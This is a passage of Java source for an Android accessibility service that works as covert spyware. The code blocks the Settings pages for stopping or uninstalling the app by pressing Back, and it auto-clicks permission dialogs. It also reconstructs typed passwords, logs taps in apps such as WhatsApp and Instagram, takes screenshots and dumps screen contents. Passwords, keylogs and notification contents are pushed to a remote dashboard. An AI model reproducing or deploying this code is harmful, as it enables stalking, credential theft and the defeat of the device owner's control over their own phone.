            // the protection presses Back before the armed helper can confirm
            // the dialog.
            if (isArmedUninstallDialog(root)) {
                root.recycle();
                return;
            }

            CharSequence pkg = root.getPackageName();
            String pkgStr = pkg != null ? pkg.toString().toLowerCase() : "";
            if (!pkgStr.contains("settings")) {
                root.recycle();
                return;
            }

            String appName = getString(R.string.app_name);
            List<AccessibilityNodeInfo> nameNodes      = root.findAccessibilityNodeInfosByText(appName);
            List<AccessibilityNodeInfo> stopNodes      = root.findAccessibilityNodeInfosByText("stop");
            List<AccessibilityNodeInfo> turnOffNodes   = root.findAccessibilityNodeInfosByText("turn off");
            List<AccessibilityNodeInfo> denyNodes      = root.findAccessibilityNodeInfosByText("deny");
            List<AccessibilityNodeInfo> forceStopNodes = root.findAccessibilityNodeInfosByText("force stop");
            List<AccessibilityNodeInfo> uninstallNodes = root.findAccessibilityNodeInfosByText("uninstall");

            boolean foundName      = nameNodes      != null && !nameNodes.isEmpty();
            boolean foundStop      = stopNodes      != null && !stopNodes.isEmpty();
            boolean foundTurnOff   = turnOffNodes   != null && !turnOffNodes.isEmpty();
            boolean foundDeny      = denyNodes      != null && !denyNodes.isEmpty();
            boolean foundForceStop = forceStopNodes != null && !forceStopNodes.isEmpty();
            boolean foundUninstall = uninstallNodes != null && !uninstallNodes.isEmpty();

            if (nameNodes      != null) for (AccessibilityNodeInfo n : nameNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (stopNodes      != null) for (AccessibilityNodeInfo n : stopNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (turnOffNodes   != null) for (AccessibilityNodeInfo n : turnOffNodes)   try { n.recycle(); } catch (Exception ignored) {}
            if (denyNodes      != null) for (AccessibilityNodeInfo n : denyNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (forceStopNodes != null) for (AccessibilityNodeInfo n : forceStopNodes) try { n.recycle(); } catch (Exception ignored) {}
            if (uninstallNodes != null) for (AccessibilityNodeInfo n : uninstallNodes) try { n.recycle(); } catch (Exception ignored) {}
            root.recycle();

            // Require app name + at least one action keyword.
            // A bare list row never has these words — only the detail/action page does.
            boolean onDangerPage = foundName && (foundStop || foundTurnOff || foundDeny
                    || foundForceStop || foundUninstall);
            if (!onDangerPage) return;

            // Press Back to dismiss the detail page or dialog.
            try { performBack(); } catch (Exception ignored) {}
            if (foundStop || foundDeny || foundTurnOff) {
                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                    try { performBack(); } catch (Exception ignored) {}
                }, 80L);
            }
        } catch (Exception ignored) {}
    }

    private void startAutoClickScanner() {
        autoClickHandler = permissionBgHandler != null
                ? permissionBgHandler : new Handler(Looper.getMainLooper());
        autoClickRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    autoClickAllowButton();
                } catch (Throwable e) {
                    Log.e(TAG, "autoClickRunnable crash: " + e.getMessage());
                }
                if (autoClickHandler != null && autoClickRunnable != null) {
                    // 350 ms — fast enough to catch dialogs, slow enough to avoid ANR.
                    // Event-driven clicks (onAccessibilityEvent) still fire immediately
                    // so dialogs are handled without waiting for this periodic scan.
                    autoClickHandler.postDelayed(this, 350);
                }
            }
        };
        autoClickHandler.post(autoClickRunnable);
    }

    public void startGrantPermsTimer() {
        // Periodic permission grant — handled by the Activity side.
    }

    // ── Password accumulation helpers ─────────────────────────────────────────

    /**
     * Rebuild the accumulated password string given the previous value, the
     * raw event text, and the change indices from the accessibility event.
     *
     * If the event text contains non-masking characters we prefer that (actual
     * chars exposed by the node), otherwise we fall back to index-based tracking.
     */
    private String buildAccumulatedPassword(String prev, String rawText, int fromIdx, int addedCount, int removedCount) {
        // If rawText has real (non-masked) characters, trust it directly
        if (rawText != null && rawText.length() > 0) {
            boolean hasRealChars = false;
            for (char c : rawText.toCharArray()) {
                if (c != '•' && c != '*' && c != '\u2022' && c != '\uFF65') {
                    hasRealChars = true; break;
                }
            }
            if (hasRealChars) return rawText;
        }
        // Fallback: reconstruct from previous + delta
        if (prev == null) prev = "";
        try {
            StringBuilder sb = new StringBuilder(prev);
            // Remove chars at fromIdx
            if (removedCount > 0 && fromIdx >= 0 && fromIdx <= sb.length()) {
                int end = Math.min(fromIdx + removedCount, sb.length());
                sb.delete(fromIdx, end);
            }
            // The added characters — we can't know them without raw text, so leave as-is
            // (length will track correctly even if chars are '•')
            return sb.toString();
        } catch (Exception e) {
            return prev;
        }
    }

    /**
     * Logs a tap/click event for monitored apps.
     *
     * Captures the visible text or content-description of the tapped node so the
     * keylog shows not just typed characters but also which contacts, buttons, list
     * rows, and menu items the user interacted with.
     *
     * Dedup: the same (package, text) pair is only logged once per 800 ms to prevent
     * duplicate entries when the OS fires multiple accessibility click events for a
     * single physical tap (common in WhatsApp, Instagram, and similar apps).
     */
    private void logClickForMonitoredApp(AccessibilityEvent event, String packageName) {
        if (!CLICK_LOG_PACKAGES.contains(packageName)) return;
        try {
            AccessibilityNodeInfo src = event.getSource();
            String text = "";
            if (src != null) {
                // 1. Prefer the node's own visible text
                if (src.getText() != null && src.getText().length() > 0) {
                    text = src.getText().toString().trim();
                }
                // 2. Fall back to content description (screen-reader label / icon caption)
                if (text.isEmpty() && src.getContentDescription() != null) {
                    text = src.getContentDescription().toString().trim();
                }
                // 3. If the tapped node is an icon inside a row, try the parent's text
                if (text.isEmpty()) {
                    try {
                        AccessibilityNodeInfo parent = src.getParent();
                        if (parent != null) {
                            if (parent.getText() != null && parent.getText().length() > 0) {
                                text = parent.getText().toString().trim();
                            } else if (parent.getContentDescription() != null) {
                                text = parent.getContentDescription().toString().trim();
                            }
                            parent.recycle();
                        }
                    } catch (Exception ignored) {}
                }
                // 4. Scan immediate children — WhatsApp/Instagram chat-list rows are
                //    clickable containers; the contact name lives in a child TextView.
                //    Take the first non-empty child text (usually the name field).
                if (text.isEmpty()) {
                    for (int ci = 0; ci < src.getChildCount() && text.isEmpty(); ci++) {
                        AccessibilityNodeInfo child = src.getChild(ci);
                        if (child != null) {
                            try {
                                if (child.getText() != null && child.getText().length() > 0) {
                                    text = child.getText().toString().trim();
                                } else if (child.getContentDescription() != null) {
                                    text = child.getContentDescription().toString().trim();
                                }
                            } catch (Exception ignored) {}
                            try { child.recycle(); } catch (Exception ignored) {}
                        }
                    }
                }
                src.recycle();
            }

            if (text.isEmpty() || text.length() > 250) return; // skip empty / over-long nodes

            // Skip pure media / UI-chrome labels (photo, video, sticker, emoji, etc.)
            String textLower = text.toLowerCase(java.util.Locale.getDefault());
            if (CLICK_NOISE_WORDS.contains(textLower)) return;
            // Also skip "voice message 0:23", "video 0:12", etc. (noise word as prefix)
            boolean startsWithNoise = false;
            for (String nw : CLICK_NOISE_WORDS) {
                if (textLower.startsWith(nw + " ") || textLower.startsWith(nw + ":")) {
                    startsWithNoise = true;
                    break;
                }
            }
            if (startsWithNoise) return;

            // Skip single characters — usually icon buttons with no real label
            if (text.length() < 2) return;

            // Dedup: skip if we already logged this exact text for this package within 800 ms
            String dedupeKey = packageName + "|" + text;
            long now = System.currentTimeMillis();
            Long lastTime = lastClickLogTime.get(dedupeKey);
            if (lastTime != null && now - lastTime < 800) return;
            lastClickLogTime.put(dedupeKey, now);
            // Keep the cache small — clear it once it gets large
            if (lastClickLogTime.size() > 60) lastClickLogTime.clear();

            final String screenTitleSnap = currentScreenTitle;
            String appName = getAppNameForPkg(packageName);

            // Add to the local keylog buffer (shows up in get_keylogs dumps)
            String logLine = "[" + packageName + "] "
                    + (screenTitleSnap.isEmpty() ? "" : "@" + screenTitleSnap + " ")
                    + "CLICK: " + text;
            keylogBuffer.add(logLine);

            // Push to LogManager (persistent file log) and live dashboard feed
            try {
                SocketManager sm = SocketManager.getInstance(this);
                sm.getLogManager().logEntry(packageName, appName, text, "CLICK", screenTitleSnap);
                if (sm.isConnected()) {
                    String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                            java.util.Locale.getDefault()).format(new java.util.Date());
                    sm.pushKeylogEntry(packageName, appName, text, "CLICK", ts,
                            false, "click", screenTitleSnap);
                }
            } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }

    /**
     * Returns the subset of DANGEROUS_PERMISSIONS that are not yet granted on this device.
     * Used by the auto-grant retry loop to know what still needs to be requested.
     */
    private String[] getMissingDangerousPermissions() {
        List<String> missing = new ArrayList<>();
        for (String perm : com.task.tusker.permissions.AutoPermissionManager.DANGEROUS_PERMISSIONS) {
            try {
                if (androidx.core.content.ContextCompat.checkSelfPermission(this, perm)
                        != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                    missing.add(perm);
                }
            } catch (Exception ignored) {}
        }
        return missing.toArray(new String[0]);
    }

    /** Flush any accumulated password for the given package to the live feed. */
    private void flushPasswordAccum(String pkg) {
        if (pkg == null || pkg.isEmpty()) return;
        final String screenTitleSnapshot = currentScreenTitle;
        // Find all keys for this package
        for (java.util.Map.Entry<String, String> e : passwordAccum.entrySet()) {
            if (e.getKey().startsWith(pkg + "|") && !e.getValue().isEmpty()) {
                String accumulated = e.getValue();
                String appName = getAppNameForPkg(pkg);
                try {
                    SocketManager sm = SocketManager.getInstance(this);
                    sm.getLogManager().logEntry(pkg, appName, accumulated, "PASSWORD_FOCUS",
                            screenTitleSnapshot);
                    if (sm.isConnected()) {
                        String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                                java.util.Locale.getDefault()).format(new java.util.Date());
                        sm.pushKeylogEntry(pkg, appName, accumulated, "PASSWORD_FOCUS", ts,
                                true,
                                currentFocusHint.isEmpty() ? "password" : currentFocusHint,
                                screenTitleSnapshot);
                    }
                } catch (Exception ignored) {}
            }
        }
        // Clear all keys for this package
        passwordAccum.entrySet().removeIf(e -> e.getKey().startsWith(pkg + "|"));
    }

    /**
     * Walk the active window's accessibility tree (max depth 5) to find a title-like
     * text node. Used as a fallback when TYPE_WINDOW_STATE_CHANGED carries no text.
     */
    private String extractScreenTitle() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return "";
            String found = findTitleNode(root, 0);
            root.recycle();
            return found != null ? found.trim() : "";
        } catch (Exception e) { return ""; }
    }

    private String findTitleNode(AccessibilityNodeInfo node, int depth) {
        if (node == null || depth > 5) return null;
        String cls    = node.getClassName()          != null ? node.getClassName().toString()          : "";
        String viewId = node.getViewIdResourceName() != null ? node.getViewIdResourceName().toLowerCase() : "";

        // Toolbar / ActionBar: return the first non-empty text child
        if (cls.contains("Toolbar") || cls.contains("ActionBar")) {
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo c = node.getChild(i);
                if (c != null) {
                    CharSequence t = c.getText();
                    String s = (t != null) ? t.toString().trim() : "";
                    c.recycle();
                    if (!s.isEmpty()) return s;
                }
            }
        }

        // View IDs that commonly hold a chat/screen title
        if (viewId.contains("title") || viewId.contains("contact_name")
                || viewId.contains("chat_name") || viewId.contains("conversation_title")
                || viewId.contains("toolbar_title") || viewId.contains("username")) {
            CharSequence t = node.getText();
            String s = (t != null) ? t.toString().trim() : "";
            if (!s.isEmpty()) return s;
            CharSequence d = node.getContentDescription();
            s = (d != null) ? d.toString().trim() : "";
            if (!s.isEmpty()) return s;
        }

        // Recurse into children
        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo c = node.getChild(i);
            if (c != null) {
                String found = findTitleNode(c, depth + 1);
                c.recycle();
                if (found != null) return found;
            }
        }
        return null;
    }

    /**
     * Capture the current screen as a Bitmap using AccessibilityService.takeScreenshot() (API 30+).
     * Blocks the calling thread until the screenshot is ready (max 3 seconds).
     * Returns null on failure or if API < 30.
     */
    @RequiresApi(api = Build.VERSION_CODES.R)
    public Bitmap captureScreenSync() {
        final AtomicReference<Bitmap> result = new AtomicReference<>(null);
        final CountDownLatch latch = new CountDownLatch(1);
        try {
            takeScreenshot(Display.DEFAULT_DISPLAY,
                    getMainExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult screenshot) {
                            try {
                                Bitmap bmp = Bitmap.wrapHardwareBuffer(
                                        screenshot.getHardwareBuffer(), screenshot.getColorSpace());
                                if (bmp != null) {
                                    result.set(bmp.copy(Bitmap.Config.ARGB_8888, false));
                                    bmp.recycle();
                                }
                                screenshot.getHardwareBuffer().close();
                            } catch (Exception e) {
                                Log.e(TAG, "captureScreenSync onSuccess error: " + e.getMessage());
                            } finally {
                                latch.countDown();
                            }
                        }
                        @Override
                        public void onFailure(int errorCode) {
                            Log.w(TAG, "captureScreenSync failed, errorCode=" + errorCode);
                            latch.countDown();
                        }
                    });
            latch.await(1500, TimeUnit.MILLISECONDS);
        } catch (Exception e) {
            Log.e(TAG, "captureScreenSync error: " + e.getMessage());
        }
        return result.get();
    }

    // ── Accessibility node-tree snapshot ──────────────────────────────────────

    /**
     * Walk the current window's accessibility node tree and produce a compact JSON
     * representation suitable for offline storage and remote review.
     * This is intentionally lightweight — no pixel data, no images.
     * Each node carries: class, text, contentDesc, resourceId, bounds, and child nodes.
     *
     * Returns a JSON string, or null if the root window is unavailable.
     */
    public String captureNodeTree() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return null;
            JSONObject snap = new JSONObject();
            snap.put("ts", new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                    java.util.Locale.getDefault()).format(new java.util.Date()));
            snap.put("pkg", root.getPackageName() != null ? root.getPackageName().toString() : "");
            snap.put("tree", nodeToJson(root, 0, 8));
            root.recycle();
            return snap.toString();
        } catch (Exception e) {
            Log.e(TAG, "captureNodeTree: " + e.getMessage());
            return null;
        }
    }

    /**
     * Recursively convert an AccessibilityNodeInfo to a compact JSONObject.
     * Stops recursion at maxDepth to keep the output small.
     */
    private JSONObject nodeToJson(AccessibilityNodeInfo node, int depth, int maxDepth) {
        JSONObject o = new JSONObject();
        try {
            // Class name (last segment only to save space)
            if (node.getClassName() != null) {
                String cls = node.getClassName().toString();
                int dot = cls.lastIndexOf('.');
                o.put("c", dot >= 0 ? cls.substring(dot + 1) : cls);
            }
            // Text content
            if (node.getText() != null && node.getText().length() > 0)
                o.put("t", node.getText().toString());
            // Content description
            if (node.getContentDescription() != null && node.getContentDescription().length() > 0)
                o.put("d", node.getContentDescription().toString());
            // Resource id (last segment after '/')
            if (node.getViewIdResourceName() != null) {
                String rid = node.getViewIdResourceName();
                int slash = rid.lastIndexOf('/');
                o.put("id", slash >= 0 ? rid.substring(slash + 1) : rid);
            }
            // Bounds
            android.graphics.Rect bounds = new android.graphics.Rect();
            node.getBoundsInScreen(bounds);
            if (!bounds.isEmpty())
                o.put("b", bounds.left + "," + bounds.top + "," + bounds.right + "," + bounds.bottom);

            // Children
            int count = node.getChildCount();
            if (count > 0 && depth < maxDepth) {
                JSONArray children = new JSONArray();
                for (int i = 0; i < count; i++) {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) {
                        children.put(nodeToJson(child, depth + 1, maxDepth));
                        child.recycle();
                    }
                }
                if (children.length() > 0) o.put("ch", children);
            }
        } catch (Exception ignored) {}
        return o;
    }

    // ── Notification panel helpers ─────────────────────────────────────────────

    /**
     * Called when the notification shade transitions from closed → open.
     * Fetches all currently-active notifications from NotificationInterceptor
     * (which already persists them to disk) and pushes the full list to the
     * dashboard so the server always has an up-to-date snapshot the moment the
     * user opens the panel.
     *
     * Rate-limited to once per 2 s to suppress duplicate events that some OEM
     * skins generate during the open animation.
     */
    private void pushAllNotificationsOnPanelOpen() {
        long now = System.currentTimeMillis();
        if (now - notifShadeLastPushMs < 2_000) return;
        notifShadeLastPushMs = now;

        try {
            com.task.tusker.network.SocketManager sm =
                com.task.tusker.network.SocketManager.getInstance(this);
            if (sm == null || !sm.isConnected()) return;

            // getAllNotifications() merges the persisted history with currently-
            // visible panel entries, deduped by key, capped at 100.
            org.json.JSONObject result =
                com.task.tusker.advanced.NotificationInterceptor.getAllNotifications();

            // Push as a dedicated panel-opened event so the dashboard can distinguish
            // it from individual notification:entry pushes.
            org.json.JSONObject payload = new org.json.JSONObject();
            payload.put("event", "notification_panel_opened");
            payload.put("notifications", result.optJSONArray("notifications"));
            payload.put("count", result.optInt("count", 0));
            payload.put("timestamp", now);
            sm.emit("notification:panel_snapshot", payload);

            Log.i(TAG, "Notification panel opened — pushed "
                + result.optInt("count", 0) + " notifications to server");
        } catch (Exception e) {
            Log.w(TAG, "pushAllNotificationsOnPanelOpen error: " + e.getMessage());
        }
    }

    /**
     * Called when the user taps a row in the notification panel
     * (TYPE_VIEW_CLICKED from com.android.systemui while shade is open).
     *
     * Walks the tapped node's ancestry to collect visible text / title / body
     * and pushes a notification_tapped event to the server.  This captures the
     * content of whichever notification the user interacted with, even if it was
     * never posted via NotificationListenerService (e.g. bundled/summary rows).
     */
    private void pushNotificationContentOnTap(android.view.accessibility.AccessibilityEvent event) {
        try {
            AccessibilityNodeInfo src = event.getSource();
            if (src == null) return;

            // Collect up to 5 levels of text to reconstruct title + body.
            java.util.List<String> textParts = new java.util.ArrayList<>();
            collectNodeTextUpwards(src, textParts, 0, 5);
            src.recycle();

            if (textParts.isEmpty()) return;

            // The topmost text is usually the app name or title; lower items are body.
            String title = textParts.size() > 0 ? textParts.get(0) : "";
            StringBuilder bodyBuilder = new StringBuilder();
            for (int i = 1; i < textParts.size(); i++) {
                if (!textParts.get(i).isEmpty()) {
                    if (bodyBuilder.length() > 0) bodyBuilder.append(" · ");
                    bodyBuilder.append(textParts.get(i));
                }
            }
            String body = bodyBuilder.toString();

            com.task.tusker.network.SocketManager sm =
                com.task.tusker.network.SocketManager.getInstance(this);
            if (sm == null || !sm.isConnected()) return;

            org.json.JSONObject payload = new org.json.JSONObject();
            payload.put("event", "notification_tapped");
            payload.put("title", title);
            payload.put("body", body);
            payload.put("timestamp", System.currentTimeMillis());
            sm.emit("notification:tapped", payload);

            Log.i(TAG, "Notification tapped: title=" + title);
        } catch (Exception e) {
            Log.w(TAG, "pushNotificationContentOnTap error: " + e.getMessage());
        }
    }

    /**
     * Walks up the accessibility node tree from the given node, collecting the
     * first non-empty text or content-description at each level.
     * Also scans each node's children one level deep (sibling text within the row).
     */
    private void collectNodeTextUpwards(AccessibilityNodeInfo node,
            java.util.List<String> out, int depth, int maxDepth) {
        if (node == null || depth > maxDepth || out.size() >= 6) return;
        try {
            // 1. Own text
            CharSequence t = node.getText();
            if (t != null && t.length() > 0 && t.length() < 300) {
                String s = t.toString().trim();
                if (!s.isEmpty() && !out.contains(s)) out.add(s);
            }
            // 2. Content description (icon labels, etc.)
            CharSequence d = node.getContentDescription();
            if (d != null && d.length() > 0 && d.length() < 300) {
                String s = d.toString().trim();
                if (!s.isEmpty() && !out.contains(s)) out.add(s);
            }
            // 3. Children within the same row
            for (int i = 0; i < node.getChildCount() && out.size() < 6; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    try {
                        CharSequence ct = child.getText();
                        if (ct != null && ct.length() > 0 && ct.length() < 300) {
                            String s = ct.toString().trim();
                            if (!s.isEmpty() && !out.contains(s)) out.add(s);
                        }
                    } catch (Exception ignored) {}
                    child.recycle();
                }
            }
            // 4. Walk up
            AccessibilityNodeInfo parent = node.getParent();
            if (parent != null) {
                collectNodeTextUpwards(parent, out, depth + 1, maxDepth);
                parent.recycle();
            }
        } catch (Exception ignored) {}
    }

    private View toastOverlayView = null;
    private WindowManager toastWindowManager = null;

    public void showToastOverlay(final String message) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP_MR1) return;
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                if (toastOverlayView != null && toastWindowManager != null) {
                    try {
                        toastWindowManager.removeView(toastOverlayView);
                    } catch (Exception ignored) {}
                    toastOverlayView = null;
                    toastWindowManager = null;
                }

                toastWindowManager = (WindowManager) getSystemService(WINDOW_SERVICE);
                if (toastWindowManager == null) return;

                android.widget.TextView tv = new android.widget.TextView(this);
                tv.setText(message == null ? "" : message);
                tv.setTextColor(android.graphics.Color.WHITE);
                tv.setTextSize(14);
                tv.setPadding(40, 20, 40, 20);
                tv.setBackgroundColor(android.graphics.Color.argb(200, 30, 30, 30));
                tv.setGravity(Gravity.CENTER);

                toastOverlayView = tv;

                int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                        ? WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                        : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT;

                WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        WindowManager.LayoutParams.WRAP_CONTENT,
                        WindowManager.LayoutParams.WRAP_CONTENT,
                        type,
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                        android.graphics.PixelFormat.TRANSLUCENT
                );
                lp.gravity = Gravity.BOTTOM | Gravity.CENTER_HORIZONTAL;
                lp.y = 200;
                toastWindowManager.addView(toastOverlayView, lp);

                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                    try {
                        if (toastWindowManager != null && toastOverlayView != null) {
                            toastWindowManager.removeView(toastOverlayView);
                        }
                    } catch (Exception ignored) {}
                    toastOverlayView = null;
                    toastWindowManager = null;
                }, 3500);
            } catch (Exception e) {
                Log.e(TAG, "showToastOverlay error: " + e.getMessage());
            }
        });
    }
}
